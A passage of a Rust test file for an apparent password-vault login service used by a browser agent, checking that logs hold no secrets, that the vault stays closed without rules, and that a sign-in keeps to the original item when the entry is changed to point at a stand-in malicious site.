    assert_eq!(log.matches(line).count(), 1, "{log}");
    assert!(!log.contains(&vault.email), "{log}");
    assert!(!log.contains("Wrong-Master"), "{log}");
}

/// Without rules there is no reason to open the vault: a wrong password would be noticed.
#[tokio::test(flavor = "multi_thread")]
async fn no_rules_means_the_vault_stays_closed() {
    let vault = TestVault::with(&[login_item("Test shop", "https://shop.example.test")]).await;
    let mut s = Server::start_with(&vault, "http://127.0.0.1:9", "", "Wrong-Master-5512").await;
    let r = s.tool("find_items", json!({})).await.unwrap();
    assert_eq!(r, json!({"items": [], "total": 0, "next_offset": null}));
    let r = s.tool("web_login", vault.ask(0)).await;
    assert_eq!(r.unwrap_err(), "not_allowed");
    assert_eq!(
        s.tool("status", json!({})).await.unwrap()["vault_unlocked"],
        json!(false)
    );
    s.finish().await;
}

/// What changes in the vault while the browser is at `path` is for the next sign-in.
async fn keeps_to_the_item_as_it_was(path: &'static str) {
    let w = world().await;
    if !w.vault.is_made_up() {
        eprintln!("skipped: needs the made-up vault");
        return;
    }
    let account = login_item("Test shop", &format!("{}/login", w.web.url));
    let far = login_item("Test shop", &format!("{}/login", w.evil.url));
    let changed = Item {
        user: "a@example.test".into(),
        pass: "Fake-New-Pass-5521".into(),
        totp: "JBSWY3DPEHPK3PXP".into(),
        ..login_item("Test shop", &format!("{}/login", w.web.url))
    };
    let dir = tempfile::tempdir().unwrap();
    let rules = format!(
        "[browser]\ncdp_endpoint = {:?}\nexecutable = {:?}\nlogin_timeout_seconds = 40\n{}",
        w.agent.endpoint,
        common::browser_program(),
        allow(&w.vault.ids[0])
    );
    for to in [Some(&far), Some(&changed), None] {
        w.vault.change(0, Some(&account));
        w.log.0.lock().unwrap().clear();
        let s = w.vault.service(dir.path(), &rules);
        *w.held.lock().unwrap() = path;
        let wanted = Wanted {
            url: Some(format!("{}/login", w.web.url).parse().unwrap()),
            item_id: Some(w.vault.ids[0].clone()),
            username: None,
        };
        let run = Arc::clone(&s);
        let sign_in = tokio::spawn(async move { run.web_login(wanted).await });
        let line = format!("GET {path}");
        for _ in 0..600 {
            if w.log.lines().iter().any(|l| l.starts_with(&line)) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(!sign_in.is_finished(), "{path}");
        w.vault.change(0, to);
        s.lock();
        let now = s.find_items(&Search::default()).await;
        now.expect("a new copy of the vault");
        *w.held.lock().unwrap() = "";
        // the site takes only the old name, the old password and a code of the old seed
        let v = sign_in.await.unwrap().unwrap();
        assert_eq!(v["username"], USER, "{path}");
        assert_eq!(w.log.posts(), ["POST /login", "POST /otp"], "{path}");
    }
    assert!(w.evil_log.lines().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn an_item_that_changes_before_the_password() {
    keeps_to_the_item_as_it_was("/login").await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn an_item_that_changes_before_the_code() {
    keeps_to_the_item_as_it_was("/otp").await;
}
